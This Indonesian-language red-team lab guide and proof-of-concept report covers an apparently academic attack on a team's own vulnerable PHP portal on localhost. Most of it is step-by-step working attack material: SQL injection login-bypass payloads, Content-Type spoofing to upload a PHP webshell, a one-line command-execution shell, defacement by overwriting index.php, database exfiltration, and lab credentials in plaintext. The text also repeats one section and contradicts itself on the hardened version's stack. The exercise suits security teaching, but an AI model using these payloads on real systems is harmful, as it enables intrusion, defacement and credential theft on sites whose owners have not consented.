1. Klik **Forward**
2. Response: `302 Found` + `Location: dashboard.php`
3. **🎉 MASUK sebagai admin tanpa password!**

---

## 🐚 FASE 3 — UPLOAD WEBSHELL (Arsa)

### 3.1 Intercept upload
1. Burp **Intercept ON**
2. Di dashboard → form "Unggah Media" → pilih `shell.php`
3. Klik Upload → Burp nangkep:

```http
POST /upload.php HTTP/1.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary
Cookie: PHPSESSID=...

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: application/x-php      ← INI DICEK SERVER!

<?php ...kode shell...
------WebKitFormBoundary--
```

### 3.2 Spoof Content-Type
Ubah baris:
```
Content-Type: application/x-php
```
menjadi:
```
Content-Type: image/jpeg
```

### 3.3 Forward & verifikasi
1. Klik **Forward**
2. Response: `{"status":"ok","saved_as":"shell.php"}`
3. Buka `http://127.0.0.1:8000/uploads/shell.php`
4. **🎉 Web shell muncul!**

---

## 🔥 FASE 4 — DEFACE (Ali)

### 4.1 Buka shell lo
```
http://127.0.0.1:8000/uploads/shell.php
```

### 4.2 Upload & Overwrite (panel merah paling atas)
1. Di section **"💀 DEFACE: UPLOAD & OVERWRITE"**
2. Klik "Pilih file" → cari `deface_page.html`
3. Target otomatis: `../index.php` (jangan diubah!)
4. Klik **"⚠️ OVERWRITE SEKARANG"**
5. Muncul status hijau: **"OVERWRITE BERHASIL!"**

### 4.3 Verifikasi
Buka `http://127.0.0.1:8000/` → 💀 **HACKED BY RED TEAM 2!**

---

## 🗄️ FASE 5 — DATA EXFIL (Lutfi)

### 5.1 Via command line shell
Di shell lo, command line (kanan atas), jalankan:
```bash
base64 ../portal.db
```
Copy output base64 → decode → simpan `stolen_portal.db`

### 5.2 Bongkar database
```bash
sqlite3 stolen_portal.db "SELECT * FROM users"
```
→ **KREDENSIAL ADMIN TERBONGKAR!**

---

## 🛡️ FASE 6 — RE-TEST v2 (Andi)

1. Alya switch: `./run_v2.sh`
2. Ulangi semua serangan → **semua GAGAL!**
3. Buka `http://127.0.0.1:8000/soc.php` → semua serangan tercatat!

---

# ⚡ BAGIAN TOOLS OTOMATIS (Arsa's Arsenal)

Cara cepat pakai script Python buatan Arsa.

```bash
cd red-team

# 1. Kelvin — SQLi bypass (dapetin cookie)
python3 sqli_login.py http://127.0.0.1:8000
#   → output: cookie.txt

# 2. Arsa — upload shell (default shell.php)
python3 upload_webshell.py http://127.0.0.1:8000
#   → output: webshell_url.txt

# 3. Ali — buka browser, akses URL di webshell_url.txt
#   → upload deface → overwrite index.php

# 4. Lutfi — curi database
python3 db_exfil.py http://127.0.0.1:8000

# 5. Andi — re-test v2 (upload PNG valid harus BERHASIL)
python3 test_normal_upload.py http://127.0.0.1:8000
```

---

## 📝 Referensi Cepat

### SQLi Payload
```
username=admin' --
username=admin' OR '1'='1
username=dosen' UNION SELECT 1,2,3,4--
```

### Content-Type Spoofing
```
Asli:       Content-Type: application/x-php
Spoof:      Content-Type: image/jpeg
```

### Command di shell.php
```bash
whoami                    # user server
id                        # info user
ls -la ../                # lihat folder root
cat ../config.php         # baca config
cat ../portal.db          # baca database (binary, pake base64)
base64 ../portal.db       # extract database
```

### Endpoint target v1
```
GET  /                  → homepage
POST /login.php         → login (SQLi)
GET  /dashboard.php     → panel (perlu login)
POST /upload.php        → upload (file upload vuln)
GET  /api_posts.php     → JSON API
GET  /uploads/<file>    → file terupload (shell!)
```

---

## ⚠️ ETIKA

- HANYA untuk localhost milik Tim 2
- JANGAN ke website orang lain tanpa izin tertulis
- Ini simulasi akademik — bukan serangan sungguhan
---

# 🔥 Burp Suite Attack Guide — Red Team 2

> **Skenario:** Serangan penuh ke `v1-vulnerable` (PHP) — dari recon sampai defacement.
> **Timeline:** Kelvin upload webshell → Ali ambil alih & deface.
> 
> Semua langkah dibuat **manual & realistis** — bukan cuma prototipe. Lo beneran jadi hacker.

---

## 📡 PERSIAPAN

### 1. Tools
- **Burp Suite Community Edition** (terinstall di Kali Linux / bisa download dari [portswigger.net](https://portswigger.net/burp/communitydownload))
- **Browser** (Firefox/Chrome dengan proxy diarahkan ke Burp `127.0.0.1:8080`)
- **Target:** `http://127.0.0.1:8000` (atau URL tunnel dari Alya)

### 2. Setup Proxy
1. Buka Burp Suite → tab **Proxy** → **Intercept** → pastikan `Intercept is on`
2. Set browser proxy ke `127.0.0.1:8080`
3. Install **Burp Certificate** di browser (opsional, untuk HTTPS):
   - Buka `http://burpsuite` di browser
   - Download CA Certificate → Import ke browser trusted store

### 3. Konfigurasi Target Scope
1. Burp → tab **Target** → **Site map**
2. Klik kanan → **Add to scope**
3. Masukkan: `http://127.0.0.1:8000`

---

## 🔍 FASE 1: RECONNAISSANCE (Adit)

### 1.1 Mapping Endpoint
Buka browser biasa (tanpa Burp), jelajahi target:
```
GET http://127.0.0.1:8000/             → Halaman utama (index.php)
GET http://127.0.0.1:8000/login.php    → Halaman login staf
```
Di Burp tab **Target** → **Site map**, lo akan lihat semua URL yang pernah diakses.

### 1.2 Analisis Form Upload
1. Akses `http://127.0.0.1:8000/login.php`
2. Login normal dulu (opsional untuk lihat dashboard):
   - Username: `admin`
   - Password: `AdminKampus#2026`
3. Masuk ke `dashboard.php`
4. Di dashboard, lihat form "Unggah Media":
   ```
   <input type="file" accept=".jpg,.jpeg,.png" />
   ```
   **Catatan:** `accept=".jpg,.jpeg,.png"` **hanya validasi di browser!** Bisa di-bypass dengan Burp Suite.

### 1.3 Inspeksi Source Code (DevTools)
1. Klik kanan → **Inspect** → tab **Network**
2. Upload file gambar biasa, lihat request-nya:
   ```
   POST /upload.php
   Content-Type: multipart/form-data
   ```
3. Response: `{"status":"ok","saved_as":"namafile.jpg","url":"uploads/namafile.jpg"}`
4. Coba akses file yang terupload: `http://127.0.0.1:8000/uploads/namafile.jpg` → ✅ Muncul

**Kesimpulan Recon:** 
- Upload endpoint: `POST /upload.php`
- Hanya divalidasi di sisi client (HTML `accept` attribute)
- File disimpan di folder `uploads/` dan **bisa diakses langsung**
- Nama file **tidak diubah** — artinya PHP file bisa dieksekusi!

---

## 💉 FASE 2: SQLi LOGIN BYPASS (Kelvin)

### 2.1 Intercept Login Request
1. Burp → tab **Proxy** → **Intercept** → ON
2. Buka `http://127.0.0.1:8000/login.php`
3. Isi form bebas (contoh: username=`test`, password=`test`)
4. Klik **Masuk**
5. Burp akan menangkap request:

```http
POST /login.php HTTP/1.1
Host: 127.0.0.1:8000
Content-Type: application/x-www-form-urlencoded
Content-Length: 29

username=test&password=test
```

### 2.2 Modify Payload — SQL Injection
Di Burp, ubah body request menjadi:

```http
POST /login.php HTTP/1.1
Host: 127.0.0.1:8000
Content-Type: application/x-www-form-urlencoded
Content-Length: 29

username=admin' --&password=x
```

Penjelasan payload:
- `admin'` → tutup string username
- ` --` → comment out sisa query SQL (termasuk pengecekan password)
- `password=x` → nilai dummy, tidak akan dicek karena di-comment

### 2.3 Forward & Verifikasi
1. Klik **Forward** di Burp
2. Response: `HTTP/1.1 302 Found` + `Location: dashboard.php`
3. Matikan Intercept
4. Di browser, lo sekarang MASUK KE DASHBOARD sebagai **Bagian Akademik**!

**🎉 SQLi Login Bypass BERHASIL!**

---

## 🐚 FASE 3: UPLOAD WEB SHELL (Kelvin)

**Ini bagian Kelvin:** Upload `webshell.php` dengan Content-Type spoofing.

### 3.1 Siapkan Intercept
1. Burp → **Intercept** → ON
2. Di dashboard, scroll ke **"Unggah Media"**
3. Pilih file `webshell.php` dari folder `red-team-poc/`
4. (Browser akan memperingatkan format tidak sesuai — ignore, tetep pilih)
5. Klik **Unggah Berkas**
6. Burp akan menangkap request!

### 3.2 Request Asli (Ditangkap Burp)
```http
POST /upload.php HTTP/1.1
Host: 127.0.0.1:8000
Cookie: PHPSESSID=xxxxxxxxxxxxx
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryXXXX

------WebKitFormBoundaryXXXX
Content-Disposition: form-data; name="file"; filename="webshell.php"
Content-Type: application/x-php         <-- INI YANG DICEK SERVER!

<?php ... kode webshell ... ?>
------WebKitFormBoundaryXXXX--
```

### 3.3 Modified Request — Spoof Content-Type
Di Burp, ubah `Content-Type` dari `application/x-php` menjadi `image/jpeg`:

```http
POST /upload.php HTTP/1.1
Host: 127.0.0.1:8000
Cookie: PHPSESSID=xxxxxxxxxxxxx
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryXXXX

------WebKitFormBoundaryXXXX
Content-Disposition: form-data; name="file"; filename="webshell.php"
Content-Type: image/jpeg              <-- SPOOFED! Server ngira ini gambar

<?php ... kode webshell ... ?>
------WebKitFormBoundaryXXXX--
```

### 3.4 Forward & Verifikasi
1. Klik **Forward**
2. Response: `{"status":"ok","saved_as":"webshell.php","url":"uploads/webshell.php"}`
3. Buka `http://127.0.0.1:8000/uploads/webshell.php`
4. **Web Shell interface muncul!** ⚡

**🎉 Web Shell berhasil diupload!** Sekarang lo bisa execute command di server.

---

## 💀 FASE 4: DEFACEMENT — ALI AMBIL ALIH (Ali)

**Ini klimaks-nya!** Setelah Kelvin upload webshell, **lo (Ali) yang eksekusi defacing**.

### 4.1 Buka Web Shell
Buka browser, akses:
```
http://127.0.0.1:8000/uploads/webshell.php
```

Akan muncul **terminal-style web shell** dengan file manager.

### 4.2 Jelajahi Struktur File Server
Di web shell, lo bisa:
- Lihat folder: klik `..` untuk naik direktori
- `index.php` → halaman utama target
- `login.php`, `dashboard.php` → file aplikasi
- `portal.db` → database SQLite (bisa didownload & dianalisis!)

### 4.3 Buka & Edit index.php
1. Di file manager web shell, cari file **`index.php`** (biasanya di `/` atau naik 1 level dari `uploads/`)
2. Klik nama file → masuk mode **editor**
3. Text editor akan muncul dengan isi asli `index.php`

### 4.4 Suntikkan Deface Page
1. Di terminal baru, buka file `red-team-poc/deface_page.html`
2. **Copy SELURUH isinya** (Ctrl+A → Ctrl+C)
3. Balik ke web shell editor
4. **Hapus semua isi index.php** → **Paste deface page** (Ctrl+V)
5. Klik tombol **💾 Save & Overwrite**

### 4.5 Verifikasi — Momen Kemenangan!
1. Buka tab baru, akses `http://127.0.0.1:8000/`
2. **BOOM! 💥** Halaman utama berubah total:
   - Matrix rain background
   - Glitch text "HACKED BY RED TEAM 2"
   - Skull ASCII animation
   - Typing text "We are Red Team 2. We are legion."
   - Nama anggota Red Team 2

**🎉🔥 DEFACEMENT BERHASIL! LO BARUSAN NGE-HACK WEBSITE BENERAN!**

---

## 🗄️ FASE 5: DATA EXFILTRATION — Lutfi Ambil Alih!

**Setelah Ali deface, Lutfi masuk buat curi database!** Ini ngebuktiin bahwa dampaknya bukan cuma deface (rusak tampilan), tapi juga **DATA BREACH**!

### 5.1 Via Tool `db_exfil.py` (Otomatis)
```bash
cd red-team-poc
python3 db_exfil.py http://127.0.0.1:8000
```

Tool ini otomatis:
1. Download `portal.db` dari server via webshell
2. Parse database SQLite → ekstrak semua tabel
3. Bongkar username & password (PLAINTEXT!)
4. Simpan hasil ke `stolen_credentials.txt`

### 5.2 Via Web Shell Manual (Lebih Keren!)
1. Buka webshell di browser: `http://127.0.0.1:8000/uploads/webshell.php`
2. Di command bar, jalankan:
   ```bash
   base64 ../portal.db
   ```
3. Copy output base64 → decode → simpan sebagai `stolen_portal.db`
4. Buka dengan SQLite browser:
   ```bash
   sqlite3 stolen_portal.db "SELECT * FROM users"
   ```

### 5.3 Hasil Exfiltration
```
  ╔══════════════════════════════════════════════╗
  ║  🔓 KREDENSIAL TEREKSPOSE!                  ║
  ╚══════════════════════════════════════════════╝

  👤 ID: 1
     Username : admin
     Password : AdminKampus#2026  ← PLAINTEXT!
     Role     : admin
     Nama     : Bagian Akademik

  👤 ID: 2
     Username : dosen
     Password : DosenKPL#2026  ← PLAINTEXT!
     Role     : editor
     Nama     : Koordinator KPL
```

**🗄️ DATA EXFILTRATION BERHASIL! Lutfi barusan ngebuktiin data breach!**

---

## 🎬 ALTERNATIF: Via Burp Suite Repeater (Advanced)

Buat yang pengen lebih pro, gak perlu web shell UI:

### Dengan Burp Repeater:
1. Burp → tab **Repeater**
2. Kirim request ke web shell dengan parameter overwrite:

```http
POST /uploads/webshell.php?action=overwrite&file=../index.php HTTP/1.1
Host: 127.0.0.1:8000
Content-Type: application/x-www-form-urlencoded

content=<!DOCTYPE html>...DEFACE CONTENT...
```

Atau lebih brutal lagi, langsung via terminal:

```bash
curl -X POST "http://127.0.0.1:8000/uploads/webshell.php?action=overwrite&file=../index.php" \
  -d "content=$(cat red-team-poc/deface_page.html)"
```

---

## 🔁 FASE 5: VERIFIKASI v2-HARDENED (Andi)

### Test ke v2-hardened:
1. Alya switch ke `v2-hardened` (`./run_v2.sh`)
2. Jalankan serangan yang sama via Burp Suite atau PoC script:

```bash
python3 red-team-poc/poc_deface.py http://127.0.0.1:8000
```

### Hasil yang diharapkan:
| Tahap | v2 Result |
|-------|-----------|
| SQLi Login Bypass | ❌ Ditolak (HTTP 401) — `SQLI_ATTEMPT` terdeteksi |
| Upload Web Shell | ❌ Ditolak (HTTP 403) — `BLOCKED_UPLOAD` magic bytes fail |
| Upload PNG Valid | ✅ Berhasil — disimpan sebagai UUID di `safe_uploads/` |
| Defacement | ❌ Gagal — index.php integrity INTACT |

### Cek SOC Dashboard:
Buka `http://127.0.0.1:8000/soc.php` — semua serangan tercatat!

---

## 📋 RINGKASAN PERAN

| Fase | Pelaku | Tools | Hasil |
|------|--------|-------|-------|
| 1. Recon | **Adit** | DevTools, Burp Target | Mapping endpoint, identifikasi celah |
| 2. SQLi Bypass | **Kelvin** | Tool `sqli_login.py` / Burp Intercept | Session admin didapat! |
| 3. Upload Webshell | **Arsa** | Tool `upload_webshell.py` / Burp Intercept | `webshell.php` live di server! |
| 4. **DEFACE** | **Ali** 🔥 | **Web Shell UI / Burp Repeater** | **index.php ditimpa, halaman berubah!** |
| 5. **DATA EXFIL** | **Lutfi** 🗄️ | **Tool `db_exfil.py` / Web Shell** | **Database dicuri, kredensial terbongkar!** |
| 6. Verifikasi v2 | **Andi** | Tool `test_normal_upload.py` | Semua serangan ke v2 gagal & tercatat |

---

## ⚠️ ETIKA & BATASAN
- **HANYA** untuk lingkungan `localhost` milik Tim 2
- **JANGAN PERNAH** gunakan teknik ini ke website orang lain tanpa izin tertulis
- Ini adalah **simulasi akademik** untuk pembelajaran keamanan siber
- Semua aktivitas di luar lingkungan Tim 2 adalah **ILEGAL**

---

# Proof of Concept (PoC) Report — Red Team 2

## 1. Nama Kerentanan
- **SQL Injection Authentication Bypass** (CWE-89) pada `POST /login.php`
- **Unrestricted File Upload** (CWE-434) pada `POST /upload.php`
- **Path Traversal** (CWE-22) pada penyimpanan file upload

## 2. Target
`v1-vulnerable` — Portal Informasi Akademik (PHP + SQLite) — Tim 2

## 3. Tingkat Risiko
**Critical** — Memungkinkan bypass autentikasi, upload & eksekusi web shell, dan penimpaan halaman utama (defacement).

## 4. Ringkasan Temuan

| Endpoint | Celah | Dampak |
|----------|-------|--------|
| `POST /login.php` | String interpolation di query SQL (`"SELECT ... WHERE username = '$username'"`) | Login bypass tanpa password valid |
| `POST /upload.php` | Hanya validasi `Content-Type` header (client-spoofable) | Upload file PHP berbahaya |
| `POST /upload.php` | Tidak pakai `basename()`, file disimpan dengan nama asli | Path traversal (`../index.php`) |
| Folder `uploads/` | File PHP bisa dieksekusi langsung | Remote Command Execution via web shell |

## 5. Langkah Reproduksi (Manual Step-by-Step + Tools Arsa)

### Tool Arsenal (Arsa — PoC Developer)
Arsa membangun 3 tool modular, masing-masing untuk 1 tahap serangan:
| Tool | Fungsi | Pengguna |
|------|--------|----------|
| `sqli_login.py` | SQLi bypass → session cookie | Kelvin |
| `upload_webshell.py` | Upload webshell + Content-Type spoof | Kelvin |
| `deface.py` | Web shell → overwrite index.php | Ali |

### Tahap 1 — SQLi Login Bypass (Kelvin pakai tool Arsa)
```bash
python3 sqli_login.py http://127.0.0.1:8000
# Output: cookie.txt (PHPSESSID)
```

### Tahap 1 — SQLi Login Bypass (Kelvin pakai tool Arsa)
```bash
python3 sqli_login.py http://127.0.0.1:8000
# Output: cookie.txt (PHPSESSID)
```
Atau manual via Burp Suite:
```http
POST /login.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin' --&password=x
```
**Hasil:** Session staf didapat → cookie.txt

### Tahap 2 — Upload Web Shell (Kelvin pakai tool Arsa)
```bash
python3 upload_webshell.py http://127.0.0.1:8000
# Output: webshell_url.txt
```
Atau manual via Burp Suite (Content-Type spoofing):
```http
POST /upload.php HTTP/1.1
Cookie: PHPSESSID=...

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="webshell.php"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
------WebKitFormBoundary--
```
**Hasil:** `webshell.php` live di `/uploads/webshell.php`

### Tahap 3 — DEFACE (Ali take over!) 🔥

**CARA MANUAL (lebih keren — Ali sebagai Defacing Specialist):**
1. Buka browser → akses URL di `webshell_url.txt`
2. Web Shell file manager muncul
3. Navigasi ke folder root → klik `index.php`
4. Buka `deface_page.html` → copy semua
5. Paste ke editor webshell → **Save & Overwrite**
6. Refresh homepage → **BOOM! DEFACED!** 💀

**Atau via terminal (pakai tool Arsa):**
```bash
python3 deface.py http://127.0.0.1:8000
```

### Tahap 4 — Verifikasi
Buka `GET /` — halaman utama menampilkan deface page Red Team 2 dengan Matrix rain, glitch text, dan skull ASCII animation.

## 6. Dampak
1. Penyerang dapat **melewati login** tanpa kredensial valid
2. Penyerang dapat **mengunggah web shell** (PHP backdoor)
3. Web shell memberikan **Remote Command Execution** penuh di server
4. Penyerang dapat **menimpa halaman utama** (defacement)
5. Semua konten portal dapat **dihapus/dimodifikasi**

## 7. Hasil Re-Test (`v2-hardened` - Flask)

| Pengujian | v1-vulnerable (PHP) | v2-hardened (PHP) |
|-----------|---------------------|---------------------|
| SQLi Login Bypass | ✅ Berhasil (HTTP 302) | ❌ Ditolak (HTTP 401) — `SQLI_ATTEMPT` |
| Upload Web Shell (.php spoofed as image/jpeg) | ✅ Berhasil (HTTP 200) | ❌ Ditolak (HTTP 403) — `BLOCKED_UPLOAD` |
| Upload PNG valid | ✅ Berhasil | ✅ Berhasil (UUID rename) |
| Defacement | ✅ Berhasil | ❌ Ditolak |
| Logging & Alert | ❌ Tidak ada | ✅ Tercatat di `/soc` & Discord Webhook |

## 8. Dampak Tambahan: Data Exfiltration (Lutfi)

Setelah deface, Lutfi melakukan **post-exploitation data exfiltration**:

```bash
python3 db_exfil.py http://127.0.0.1:8000
```

**Hasil:**
- `portal.db` berhasil dicuri (`stolen_portal.db`)
- Semua username & password terekstrak (tersimpan PLAINTEXT!)
- Laporan disimpan di `stolen_credentials.txt`

**Bukti impact ganda:**
| Jenis Serangan | Pelaku | Dampak |
|---------------|--------|--------|
| Defacement | Ali | Halaman utama berubah total |
| Data Breach | Lutfi | Database + kredensial dicuri |
| Credential Theft | Lutfi | Admin password terbongkar |

## 9. Anggota Red Team 2 — Semua Aktif Menyerang!
| Nama | Peran | Aksi Serangan |
|------|-------|---------------|
| **Adit** | Reconnaissance | Memetakan target, inspeksi form, identifikasi celah |
| **Kelvin** | Exploit & Bypass | SQLi Login Bypass → dapatkan session admin |
| **Arsa** | PoC Developer & Toolsmith | Bangun 4 tools + jalankan upload webshell |
| **Ali** | Team Lead & Defacing | Buka webshell → edit index.php → paste deface → BOOM! |
| **Lutfi** | Post-Exploitation & Docs | Curi database → bongkar kredensial + susun laporan |
| **Andi** | Re-Test & Verification | Uji semua serangan ke v2 → buktikan ditolak |
